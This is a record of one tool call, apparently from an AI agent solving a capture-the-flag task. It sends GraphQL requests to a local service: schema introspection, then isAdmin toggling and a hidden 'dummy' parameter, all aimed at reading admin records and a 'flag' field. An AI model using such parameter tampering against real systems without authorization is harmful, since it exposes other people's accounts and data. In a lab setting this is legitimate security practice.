# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_arg_types","params":{"body":"{\"query\":\"{ __type(name: \\\"Query\\\") { fields { name args { name type { name kind ofType { name kind } } defaultValue } } } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"内省 users 各参数的完整类型与默认值，确认 isAdmin/dummy 的语义","tool_name":"do_http_request"},{"identifier":"t2_isadmin_false","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\", isAdmin: false) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"用 isAdmin=false 对照，观察是否影响返回的 admin 记录","tool_name":"do_http_request"},{"identifier":"t2_dummy_domain","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\", dummy: \\\"heytheregotrythis.com\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"向隐藏参数 dummy 传入域名，测试其是否为域上下文参数","tool_name":"do_http_request"}],"identifier":"probe_hidden_args"}
```

